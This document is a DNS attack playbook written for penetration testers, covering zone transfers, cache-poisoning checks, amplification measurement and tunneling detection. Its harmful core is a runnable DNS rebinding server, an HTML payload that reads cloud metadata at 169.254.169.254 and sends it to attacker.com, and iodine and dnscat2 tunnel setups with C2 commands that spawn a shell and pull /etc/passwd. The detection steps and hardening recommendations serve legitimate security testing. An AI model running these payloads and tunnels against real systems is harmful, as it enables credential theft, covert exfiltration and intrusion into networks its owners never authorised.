# DNS Attack Techniques — Cache Poisoning, Rebinding, Tunneling & Amplification

## Overview
Comprehensive playbook for DNS-based attack techniques and security testing. Covers DNS
cache poisoning concepts and detection, DNS rebinding attack setup for bypassing same-origin
policy, DNS tunneling with iodine and dnscat2 for data exfiltration, NXDOMAIN hijacking
detection, and DNS amplification testing for DDoS potential. DNS remains a foundational
attack surface because it is universally trusted and rarely monitored.

## Prerequisites
```bash
apt-get update && apt-get install -y nmap dnsutils bind9-dnsutils dnsrecon dnsenum
apt-get install -y iodine dnscat2 python3-scapy
pip install dnspython
mkdir -p /workspace/output
export TARGET="10.10.10.53"
export DOMAIN="target.com"
export NS_SERVER="ns1.target.com"
```

---

## Phase 1: DNS Reconnaissance & Service Enumeration

```bash
# Identify DNS servers
nmap -sV -p 53 -sU -sT $TARGET \
  -oN /workspace/output/${TARGET}_dns_nmap.txt

# Query SOA record for authoritative NS info
dig SOA $DOMAIN @$TARGET +noall +answer \
  | tee /workspace/output/${TARGET}_dns_soa.txt

# Enumerate all NS records
dig NS $DOMAIN +short | tee /workspace/output/${TARGET}_dns_ns.txt

# Banner grab DNS (version.bind chaos query)
dig version.bind CHAOS TXT @$TARGET +short \
  | tee /workspace/output/${TARGET}_dns_version.txt
dig authors.bind CHAOS TXT @$TARGET +short

# Test for recursive queries (open resolver)
dig @$TARGET google.com A +recurse +short
# If it resolves external domains, it's an open resolver

# Full DNS enumeration with dnsrecon
dnsrecon -d $DOMAIN -n $TARGET -t std \
  -o /workspace/output/${TARGET}_dnsrecon.txt

# Zone transfer attempt
dig AXFR $DOMAIN @$TARGET | tee /workspace/output/${TARGET}_dns_axfr.txt
dig AXFR $DOMAIN @$NS_SERVER

# dnsenum for comprehensive enumeration
dnsenum --dnsserver $TARGET --enum $DOMAIN \
  -o /workspace/output/${TARGET}_dnsenum.xml
```

---

## Phase 2: DNS Cache Poisoning Detection & Concepts

```bash
# Check for randomized source ports (mitigation against Kaminsky attack)
# Send multiple queries and observe source port randomization
for i in $(seq 1 20); do
  dig @$TARGET test${i}.example.com A +short 2>/dev/null &
done
wait
# Capture with tcpdump to check source port randomness:
# tcpdump -i eth0 -c 20 'port 53 and host $TARGET' -nn

# Check if DNSSEC is enabled (mitigates cache poisoning)
dig @$TARGET $DOMAIN DNSKEY +dnssec +short \
  | tee /workspace/output/${TARGET}_dns_dnssec.txt

# Verify DNSSEC validation
dig @$TARGET $DOMAIN A +dnssec | grep -E "flags:|RRSIG|ad" \
  | tee -a /workspace/output/${TARGET}_dns_dnssec.txt

# Check for NSEC/NSEC3 records (DNSSEC zone walking)
dig @$TARGET $DOMAIN NSEC +short
dig @$TARGET $DOMAIN NSEC3PARAM +short

# Test 0x20 encoding support (case randomization mitigation)
dig @$TARGET TaRgEt.CoM A +short

# Check TTL values (low TTLs = more frequent queries = more attack surface)
dig @$TARGET $DOMAIN A | grep -E "^$DOMAIN" | awk '{print "TTL:", $2}'

# Test for DNS rebinding protections
# Some resolvers filter private IPs in DNS responses
dig @$TARGET test-rebind.example.com A +short

# Scan for known vulnerable DNS software versions
nmap -p 53 --script dns-nsid $TARGET
```

---

## Phase 3: DNS Rebinding Attack Setup

```bash
# DNS rebinding bypasses same-origin policy by alternating DNS responses
# between attacker IP and internal target IP

# Step 1: Set up a rebinding DNS server
python3 -c "
import socket
import struct
import threading
import time

ATTACKER_IP = '203.0.113.50'
INTERNAL_IP = '169.254.169.254'
toggle = [True]

def dns_handler(sock):
    while True:
        data, addr = sock.recvfrom(1024)
        # Parse DNS query
        qname_end = data.find(b'\x00', 12)
        qname = data[12:qname_end]
        
        # Alternate between attacker and internal IP
        ip = ATTACKER_IP if toggle[0] else INTERNAL_IP
        toggle[0] = not toggle[0]
        
        ip_bytes = socket.inet_aton(ip)
        
        # Build DNS response
        response = data[:2]  # Transaction ID
        response += b'\x81\x80'  # Flags: standard response
        response += data[4:6]  # Questions
        response += b'\x00\x01'  # Answers: 1
        response += b'\x00\x00\x00\x00'  # Authority + Additional
        response += data[12:qname_end+5]  # Question section
        response += b'\xc0\x0c'  # Pointer to name
        response += b'\x00\x01\x00\x01'  # Type A, Class IN
        response += b'\x00\x00\x00\x01'  # TTL: 1 second
        response += b'\x00\x04'  # Data length: 4
        response += ip_bytes
        
        sock.sendto(response, addr)
        print(f'Responded with {ip} to {addr}')

sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
sock.bind(('0.0.0.0', 5353))
print('DNS rebinding server listening on :5353')
dns_handler(sock)
" &

# Step 2: Test rebinding locally
dig @127.0.0.1 -p 5353 rebind.test A +short
sleep 1
dig @127.0.0.1 -p 5353 rebind.test A +short

# Step 3: HTML payload that exploits DNS rebinding
cat > /workspace/output/rebind_payload.html << 'HTMLEOF'
<html>
<body>
<script>
// After DNS rebind, fetch hits internal service
setTimeout(function() {
  fetch('http://rebind.attacker.com/latest/meta-data/')
    .then(r => r.text())
    .then(data => {
      // Exfil internal data
      new Image().src = 'http://attacker.com/collect?data=' + btoa(data);
    });
}, 3000);
</script>
</body>
</html>
HTMLEOF

echo "[*] Rebinding payload written to /workspace/output/rebind_payload.html"
```

---

## Phase 4: DNS Tunneling with iodine & dnscat2

```bash
# --- iodine DNS tunnel ---
# iodine creates a full IP tunnel over DNS (TUN interface)

# Server setup (on authoritative DNS for tunnel.attacker.com)
iodined -f -c -P secretpassword 10.0.0.1 tunnel.attacker.com &

# Client connection
iodine -f -P secretpassword $TARGET tunnel.attacker.com
# Creates dns0 interface with IP 10.0.0.2
# All traffic through dns0 is tunneled over DNS queries

# Test tunnel connectivity
ping -c 3 10.0.0.1

# Use tunnel for SSH pivot
ssh user@10.0.0.1 -o "ProxyCommand=none"

# --- dnscat2 DNS tunnel ---
# dnscat2 provides encrypted C2 channel over DNS

# Server setup
dnscat2-server tunnel.attacker.com --secret=sharedsecret \
  | tee /workspace/output/${TARGET}_dnscat2_server.log &

# Client connection (from target)
# dnscat2 --secret=sharedsecret tunnel.attacker.com

# dnscat2 commands (in server console):
# sessions        — list active sessions
# session -i 1    — interact with session
# shell           — spawn a shell
# download /etc/passwd /workspace/output/passwd.txt
# upload payload.bin /tmp/payload.bin

# --- Detect DNS tunneling ---
# Look for anomalous DNS query patterns
tcpdump -i eth0 -nn 'port 53' -c 100 2>/dev/null \
  | awk '{print $NF}' | sort | uniq -c | sort -rn | head -20

# Check for long subdomain labels (tunneling indicator)
tcpdump -i eth0 -nn 'port 53' -c 50 2>/dev/null \
  | grep -oE '[a-zA-Z0-9]{30,}\.' \
  | tee /workspace/output/${TARGET}_dns_tunnel_detect.txt

# Check for high volume of TXT/NULL/CNAME queries (tunneling types)
tcpdump -i eth0 -nn 'port 53' -c 200 2>/dev/null \
  | grep -cE "TXT\?|NULL\?|CNAME\?"
```

---

## Phase 5: NXDOMAIN Hijacking Detection

```bash
# NXDOMAIN hijacking: ISP/resolver returns fake A record for non-existent domains
# instead of proper NXDOMAIN response

# Test for NXDOMAIN hijacking
RANDOM_SUB="nonexistent-$(date +%s)-test"
RESULT=$(dig @$TARGET ${RANDOM_SUB}.$DOMAIN A +short)
if [ -n "$RESULT" ]; then
  echo "NXDOMAIN HIJACKING DETECTED: $RESULT"
  echo "$RESULT" > /workspace/output/${TARGET}_nxdomain_hijack.txt
else
  echo "No NXDOMAIN hijacking detected"
fi

# Test with multiple random domains
for i in $(seq 1 10); do
  RAND="doesnotexist-${RANDOM}-$(date +%s%N | tail -c 6)"
  RESP=$(dig @$TARGET ${RAND}.invalid A +short 2>/dev/null)
  [ -n "$RESP" ] && echo "HIJACK: ${RAND}.invalid -> $RESP"
done | tee /workspace/output/${TARGET}_nxdomain_multi.txt

# Compare with known-good resolver
LEGIT=$(dig @8.8.8.8 ${RANDOM_SUB}.invalid A +short)
SUSPECT=$(dig @$TARGET ${RANDOM_SUB}.invalid A +short)
echo "Google: '$LEGIT' | Target: '$SUSPECT'"

# Check for wildcard DNS (may cause false positive)
dig @$TARGET "*.$DOMAIN" A +short \
  | tee /workspace/output/${TARGET}_dns_wildcard.txt

# Test if NXDOMAIN is returned for legitimate non-existent subdomains
dig @$TARGET absolutely-fake-subdomain.$DOMAIN A +noall +comments \
  | grep -i "NXDOMAIN\|NOERROR"

# Check for DNS sinkhole behavior
for domain in malware.testdomain.invalid phishing.testdomain.invalid c2.testdomain.invalid; do
  RESP=$(dig @$TARGET $domain A +short)
  [ -n "$RESP" ] && echo "SINKHOLE: $domain -> $RESP"
done
```

---

## Phase 6: DNS Amplification Testing

```bash
# DNS amplification: small query produces large response — used for DDoS

# Check if target is an open resolver (prerequisite for amplification)
OPEN_RESOLVER=$(dig @$TARGET google.com A +short 2>/dev/null)
if [ -n "$OPEN_RESOLVER" ]; then
  echo "OPEN RESOLVER — amplification possible"
fi

# Measure amplification factor with ANY query
# Request size vs response size
dig @$TARGET $DOMAIN ANY +bufsize=4096 2>/dev/null \
  | grep "MSG SIZE" | tee /workspace/output/${TARGET}_dns_amp_any.txt

# Test with TXT record (often large responses)
dig @$TARGET $DOMAIN TXT +bufsize=4096 2>/dev/null \
  | grep "MSG SIZE"

# Test DNSSEC-signed zones (much larger responses)
dig @$TARGET . DNSKEY +bufsize=4096 +dnssec 2>/dev/null \
  | grep "MSG SIZE"

# Calculate amplification factor
python3 -c "
import dns.resolver
import dns.message
import dns.query
import dns.rdatatype
import sys

target = '$TARGET'
domain = '$DOMAIN'

try:
    q = dns.message.make_query(domain, dns.rdatatype.ANY)
    query_size = len(q.to_wire())
    
    r = dns.query.udp(q, target, timeout=5)
    response_size = len(r.to_wire())
    
    factor = response_size / query_size
    print(f'Query size:    {query_size} bytes')
    print(f'Response size: {response_size} bytes')
    print(f'Amplification: {factor:.1f}x')
    
    if factor > 10:
        print('WARNING: High amplification factor!')
except Exception as e:
    print(f'Error: {e}')
" | tee /workspace/output/${TARGET}_dns_amplification.txt

# Test EDNS0 buffer size acceptance
dig @$TARGET $DOMAIN A +bufsize=65535 +ignore 2>/dev/null | grep "MSG SIZE"

# Check response rate limiting (RRL)
for i in $(seq 1 50); do
  dig @$TARGET $DOMAIN A +short +tries=1 +time=1 2>/dev/null &
done
wait
echo "If all 50 queries answered, no rate limiting"
```

---

## Report Template

```
# DNS Attack Assessment Report — [TARGET]
Date: [DATE]
Tester: [NAME]

## Executive Summary
[Assessment of DNS infrastructure security posture]

## Findings

### 1. DNS Service
- Open resolver: [YES/NO]
- Software/Version: [BIND/PowerDNS/etc + version]
- DNSSEC enabled: [YES/NO]
- Zone transfer allowed: [YES/NO]

### 2. Cache Poisoning Resilience
- Source port randomization: [YES/NO]
- 0x20 encoding: [YES/NO]
- DNSSEC validation: [YES/NO]

### 3. DNS Rebinding
- Private IP filtering: [YES/NO]
- Low TTL records present: [YES/NO]

### 4. DNS Tunneling
- Outbound DNS unrestricted: [YES/NO]
- Long label detection: [YES/NO]
- Query type filtering: [YES/NO]

### 5. NXDOMAIN Hijacking
- Hijacking detected: [YES/NO]
- Redirect IP: [IP if applicable]

### 6. Amplification
- Open resolver: [YES/NO]
- Max amplification factor: [Nx]
- Response rate limiting: [YES/NO]

## Risk Rating: [CRITICAL/HIGH/MEDIUM/LOW]

## Recommendations
1. Disable recursive queries for external clients
2. Deploy DNSSEC with automated key rotation
3. Implement DNS response rate limiting (RRL)
4. Block outbound DNS from non-DNS servers at firewall level
5. Monitor for long DNS labels and high query volumes (tunneling indicators)
6. Filter private IP addresses in DNS responses (rebinding protection)
7. Restrict zone transfers to authorized secondary servers only
8. Enable source port randomization and 0x20 encoding
```

---

## Pro Tips

1. **Open resolvers** are the #1 DNS risk — they enable both cache poisoning and amplification attacks
2. **DNS tunneling** bypasses most firewalls because DNS (port 53) is almost never blocked outbound
3. **DNSSEC zone walking** via NSEC records exposes all domain names — check for NSEC3 with opt-out
4. **ANY query deprecation** (RFC 8482) reduces amplification, but many servers still support it
5. **DNS rebinding** is devastating against cloud metadata services — `169.254.169.254` is the prime target
6. **iodine** provides full IP connectivity over DNS — enough bandwidth for SSH and file transfer

## Summary

DNS attack testing flow: enumerate DNS service and check version → test for open resolver → attempt zone transfer → check DNSSEC and cache poisoning mitigations → test DNS rebinding with alternating IP responses → attempt DNS tunneling with iodine/dnscat2 → detect NXDOMAIN hijacking → measure amplification factor → check for rate limiting → verify outbound DNS restrictions.
